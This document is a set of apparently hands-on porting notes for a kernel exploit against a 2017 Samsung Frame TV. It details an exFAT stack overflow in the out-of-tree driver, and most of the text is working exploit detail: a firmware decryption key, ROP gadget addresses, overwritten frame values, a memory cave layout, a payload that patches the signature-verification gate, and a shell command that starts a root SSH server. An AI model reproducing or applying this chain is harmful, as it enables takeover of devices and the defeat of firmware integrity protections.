# Kant-M (T-KTMAKUC 1410.1) exFAT chain — static evidence and port notes

Target: 2017 Samsung Frame, Kant-M platform, Tizen 3.0.0
(`T-KTMAKUC-REL-202602251505`), firmware `T-KTMAKUC` 1410.1, Linux 4.1.10
ARMv7, kernel base `0xc0008000`.

## 1. Provenance

| Item | SHA-256 |
|---|---|
| `T-KTMAKUC.zip` | `f09733b139fd4be18468ad211ba5e867496d626932a2e271027abb4bf59b2d34` |
| `upgrade.msd` | `1883734c4892a5a4da090992cbd6c41ff95a5d2405c98c6ab93b3103416069cf` |
| `out-kantm/uImage` | `0d950f3d70b51aa43303998a8a8f6cbf21dddf8f041edd4e7d5560699a00ae2a` |
| `out-kantm/platform.img` | `ab278426542896558bd1a35782f79055510dd9cd21e42ced0c1b24dd622ce6b8` |
| `kantm-analysis/kernel.bin` (base `0xc0008000`) | `98f9a77ed88f565395d18c84ada116ae4527cd65c29aef7afd265f47615dbb8a` |
| `exfat_core.ko` | `bca8156fcc0134f3ca471f0738abd5cac642a177be47cf307f8c2b6e2509d11c` |
| `exfat_fs.ko` | `573766ec18b3465258b1c7fc21bbf68d64e956edbad3d944742565f2038f24d2` |

Extraction: `unzip` → `upgrade.msd` (MSDU11), `bugficks/msddecrypt` with key
`T-KTM = d0d49d5f36f5c0da50062fbf32168f5b`, `gtors/vdfs-unpack` → VDFS4
`platform.img`.

`info.txt`: model string `T-KTMAKUC`, version 1410.1, build 20260225,
`TIZEN-3.0-TRUNK2017-KantM-RELEASE_20260225.1`.

## 2. Vulnerability geometry

The vulnerable out-of-tree exFAT driver implements `ffsReadDir` /
`exfat_get_uni_name_from_ext_entry` with no bound on the on-disk `num_ext`
field (CVE-2023-4273 class, never fixed on this generation). A crafted exFAT
volume (p1) with a large `num_ext` overflows a fixed 520-byte stack buffer
(`uniname`) inside the kernel module and overwrites the saved registers of
`ffsReadDir`:

```text
ffsReadDir (exfat_core.ko 0x25fc):
  push {r4,r5,r6,r7,r8,r9,r10,r11,r12,lr,pc}
  sub  r11, r12, #4
  sub  sp, sp, #612
  ...
  uniname = r11 - 0x230
  ...
  epilogue: sub sp, r11, #0x28
            ldm sp, {r4,r5,r6,r7,r8,r9,r10,r11,sp,pc}
```

Saved slots sit at `uniname+520 … uniname+556`. Because
`ip = r8+0x310 = uniname+1420` at the epilogue, the attacker-controlled blob is
injected at **stream offset 1420**. The vulnerable `exfat_core.ko` is
byte-identical across the Kant family; the container geometry is taken from
Kant-M2 and applies unchanged.

## 3. Kernel constants re-derived for Kant-M

All from the shipped `kernel.bin`, cross-checked via `__ksymtab` where
exported:

| Purpose | Address |
|---|---:|
| cave backing range | `0xc0008358..0xc0009000` |
| cave copy destination | `0xc00083d8` |
| `ldm ip,{r2,r3,r4,r7,r8,sb,sl,sp,lr,pc}` | `0xc051adec` |
| trampoline (`mov r6,r4; blx r9`) | `0xc0417e58` |
| copy window (`r2=r5; r1=ip; r0=r6; blx r3`) | `0xc0100904` |
| copy-window exit (`sub sp,fp,#0x24`, 9-reg pop) | `0xc0100720` |
| save-`r1` gadget | `0xc00a27b8` |
| flush wrapper | `0xc001254c` |
| `v7_coherent_kern_range` | `0xc001bfbc` |
| `memcpy` | `0xc023e740` |
| UEP gate (`SfdUepVerifyFileSignature`) | `0xc0211c70` |
| `call_usermodehelper` | `0xc00389c4` |
| `schedule_timeout_uninterruptible` | `0xc0506f44` |
| injection offset | 1420 |

`memcpy` restores only `r0,r4,pc`, so the advanced `r1 → SAVE_IP` is valid.
Static checks found zero literal/branch references into the cave and no
`set_memory_ro`/`mark_rodata_ro`/strict-RWX strings (text writable).

### The one novel gadget: copy-window trampoline

Kant-M's copy window takes its length from `r5`, which the `ldm ip` frame does
not load:

```text
0xc0100904: mov r2, r5        ; length
0xc0100908: mov r1, ip        ; source
0xc010090c: mov r0, r6        ; destination
0xc0100910: blx r3            ; memcpy
```

`copy_len` is staged in the overflow-saved `r5` slot (stream offset 524, its
zero high halfword at 526 is the reviewed fragment terminator), and `r6` is
produced from the `ldm` frame's `r4` by a two-instruction trampoline:

```text
0xc0417e58: mov r6, r4      ; destination
0xc0417e5c: blx r9          ; r9 = copy window (from the ldm frame)
```

The `ldm` frame sets `r4 = DEST`, `r9 = copy window`, `pc = trampoline`. Because
the copy-window exit is a 9-register pop (`sub sp,fp,#0x24`), the cave layout
shifts 4 bytes relative to Kant-M2:

```text
CAVE        0xc0008400   copy-window exit frame (9 registers)
DEST        0xc00083d8   memcpy destination
STORE_FRAME 0xc0008424   save-r1 epilogue frame
STAGE0      0xc0008440   coherent-flush stub
FLUSH_FRAME 0xc0008458   flush-wrapper epilogue frame
FULL        0xc000846c   payload
SAVE_IP     0xc0008d00   save-r1 stores the advanced source pointer
FAKE_SP     0xc0008e00   scratch stack
```

Trigger frame PUTS for Kant-M:

```text
524 (r5) = copy_len     (stream high half at 526 is zero)
548 (fp) = 0xc0008424
552 (sp) = 0xc0008e00
556 (pc) = 0xc051adec
```

## 4. Stage design

The payload patches the UEP gate (`0xc0211c70` → `mov r0,#2; bx lr`), flushes
the instruction cache, and calls
`call_usermodehelper("/bin/bash", ["-c", cmd], NULL, 0)`, then parks the
corrupted task with `schedule_timeout_uninterruptible`.

The validated dropbear kernel command is 86 bytes:

```text
mkdir -p /mnt;mount /dev/sda2 /mnt 2>/dev/null;[ -r /mnt/stage1.sh ]&&. /mnt/stage1.sh
```

Keeping the command tiny is critical: the injected exFAT name-stream overflow
must stay ≲ 1.85 KB. A ~2.07 KB command (long inline bootstrap) reboot-looped
the TV with a kernel oops; 86 bytes / ~1.83 KB is proven good.

p2 is not auto-mounted by storaged (a glob over `/opt/media/*` found nothing),
so the kernel command mounts `/dev/sda2` itself. `stage1.sh` detaches p1,
installs dropbear under `/opt/bin`, generates/preserves host keys under
`/opt/etc/dropbear`, and starts dropbear on `0.0.0.0:22` key-only root.

## 5. Verification and artifacts

Build pipeline: dropbear stage (`clang -target armv7-none-eabi`) → cave blob →
8 MiB exFAT trigger (`num_ext` computed from blob length) → 80 MiB
two-partition USB image. The independent verifier parses the exFAT boot sector
and FAT chain from scratch, reconstructs the 30-byte name stream and checks the
Kant-M frame words and blob bytes.

Working image:

```text
out/kant-m-dropbear/usb.img   89b77d10c6b29775eb88ed74c819e961bbec409e66fb8fa7f3a33ed5c860aee4
```

Layout: MBR; p1 exFAT `0x07` at LBA 2048 (8 MiB, crafted trigger); p2 FAT16
`0x0e` at LBA 18432 (64 MiB payload).

## 6. Operational findings

* Kernel command size budget is the most expensive failure mode: keep the
  command tiny and all logic on p2.
* p2 is not auto-mounted; mount `/dev/sda2` from the kernel command.
* macOS read gotcha: read the stick with `/dev/diskN` (buffered); raw
  `/dev/rdiskN` returned stale/empty data on the test host. The first 8 MiB
  hash is meaningless because macOS remounts p1 (`TRIG`) and rewrites its boot
  sector / adds `.Spotlight-V100` / `.fseventsd`; use the MBR gap (offset 2048)
  or first 1 MiB instead.
* Remove the stick once the shell is established; leaving it inserted across
  boots caused reboot loops on the validated unit. The UEP patch is RAM-only
  and the injected chain vanishes on power-off.
